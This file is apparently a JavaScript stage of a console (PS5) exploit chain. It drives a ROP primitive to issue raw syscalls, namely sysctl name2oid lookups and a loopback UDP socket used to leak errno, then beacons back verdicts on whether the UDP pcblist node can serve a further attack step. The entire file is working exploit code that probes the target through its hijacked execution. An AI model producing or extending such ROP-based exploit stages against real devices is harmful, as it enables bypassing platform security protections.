// Diagnose why name2oid failed for net.inet6.udp6.pcblist (prior run: name2oid=-1, so pcblist
// ENOENT was just the empty-MIB downstream). Resolve 3 names via the ROP name2oid ([0,3],2):
//   kern.ostype            -> positive CONTROL (proves the ROP name2oid mechanism works)
//   net.inet.udp.pcblist   -> v4 pcblist node present?
//   net.inet6.udp6.pcblist -> v6 node (the target)
// errno carrier snapshots the errno of the v6 name2oid specifically. Each name reports ret +
// resolved oid_bytes + mib. Non-destructive. Lint: ./lint.sh dce_n2o.js

const SYS_SOCKET = 0x61;
const SYS_BIND = 0x68;
const SYS_SENDTO = 0x85;
const SYS_RECVFROM = 0x1d;
const SYS_SYSCTL = 0xca;
// AF_INET(2), SOCK_DGRAM(2) are core.js globals.
const PORT = 0x3039;
const OIDCAP = 0x60;
const NAMES = ['kern.ostype', 'net.inet.udp.pcblist', 'net.inet6.udp6.pcblist'];

function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }
function errname(n) {
  const m = { '0': 'OK', '1': 'EPERM', '2': 'ENOENT', '13': 'EACCES', '14': 'EFAULT', '22': 'EINVAL', '42': 'ENOPROTOOPT' };
  return m['' + n] || `errno=${n}`;
}

let st = null;

function poc_run() {
  const backing = native_context.stage.backing;

  const mib03 = malloc(8);
  write32(mib03 + 0, 0); write32(mib03 + 4, 3);

  const calls = [];
  const ent = [];
  for (const nm of NAMES) {
    const ns = malloc(nm.length + 1);
    for (let i = 0; i < nm.length; i++) write8(ns + i, nm.charCodeAt(i));
    write8(ns + nm.length, 0);
    const ob = malloc(OIDCAP);
    for (let i = 0; i < OIDCAP; i += 8) write64(ob + i, 0n);
    const ol = malloc(8); write64(ol, BigInt(OIDCAP));
    const c = poc_syscall(SYS_SYSCTL, [mib03, 2, ob, ol, ns, nm.length]);
    calls.push(c);
    ent.push({ ob_off: ob - backing, ol_off: ol - backing });
  }

  // errno carrier on the v6 (last) name2oid
  const sa = malloc(16);
  for (let i = 0; i < 16; i++) write8(sa + i, 0);
  write8(sa + 0, 16); write8(sa + 1, AF_INET);
  write8(sa + 2, (PORT >> 8) & 0xff); write8(sa + 3, PORT & 0xff);
  write8(sa + 4, 0x7f); write8(sa + 7, 0x01);
  const scratch = malloc(8); write32(scratch, 0x5a5a5a5a);

  const errcall = { address: native_context.targets.errno_fn, args: [] };
  const csock = poc_syscall(SYS_SOCKET, [AF_INET, SOCK_DGRAM, 0]);
  const cbind = poc_syscall(SYS_BIND, [0, sa, 16]);
  const csend = poc_syscall(SYS_SENDTO, [0, 0, 4, 0, sa, 16]);
  const crecv = poc_syscall(SYS_RECVFROM, [0, scratch, 4, 0, 0, 0]);
  csock.forward = [{ to: cbind, arg: 0 }, { to: csend, arg: 0 }, { to: crecv, arg: 0 }];
  errcall.forward = [{ to: csend, arg: 1 }];

  // slots: 0 getpid, 1..3 name2oid calls, 4 errno_ptr, 5 csock,6 cbind,7 csend,8 crecv
  st = { n2o: [1, 2, 3], ent: ent, errptr: 4, csock: 5, cbind: 6, crecv: 8, scratch_off: scratch - backing };
  return [...calls, errcall, csock, cbind, csend, crecv];
}

function res32(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }

function poc_main() {
  if (!st) { beacon('N2O', 'state missing'); flush_beacons(); return; }
  const carrier_ok = res32(st.csock) >= 0 && res32(st.cbind) === 0 && res32(st.crecv) === 4;
  const errno_val = stage_view.getUint32(st.scratch_off, true) >>> 0;

  for (let k = 0; k < NAMES.length; k++) {
    const ret = res32(st.n2o[k]);
    const olen = Number(stage_view.getBigUint64(st.ent[k].ol_off, true) & 0xffffffffn);
    let mib = [];
    for (let i = 0; i < olen && i < OIDCAP; i += 4) mib.push(stage_view.getUint32(st.ent[k].ob_off + i, true) >>> 0);
    beacon('N2O', `${NAMES[k]}: ret=${ret} oid_bytes=${olen} mib=[${mib.join(',')}]`);
  }
  flush_beacons();

  beacon('N2O', `v6_name2oid errno=${carrier_ok ? errno_val + '(' + errname(errno_val) + ')' : 'CARRIER-FAIL'}`);
  const ctl = res32(st.n2o[0]), v4 = res32(st.n2o[1]), v6 = res32(st.n2o[2]);
  let verdict;
  if (ctl !== 0) verdict = 'CONTROL kern.ostype FAILED too — ROP name2oid mechanism is broken, not a policy result; inspect ABI.';
  else if (v6 === 0) verdict = 'v6 RESOLVED — use its mib for the pcblist dump (prior run assumption/namelen was the only bug).';
  else if (v4 === 0) verdict = 'v4 pcblist resolves but v6 does NOT — use net.inet.udp.pcblist (v4) instead; inp_faddr is 4 bytes but still attacker-content.';
  else verdict = `name2oid works (control OK) but BOTH pcblist nodes fail (errno ${errname(errno_val)}). ${errno_val === 1 || errno_val === 13 ? 'net.* name resolution MAC-gated — Candidate A dead.' : errno_val === 2 ? 'pcblist node ABSENT on PS5 (Sony removed it) — Candidate A dead via sysctl.' : 'inspect.'}`;
  beacon('N2O', `VERDICT ${verdict}`);
  flush_beacons();
}
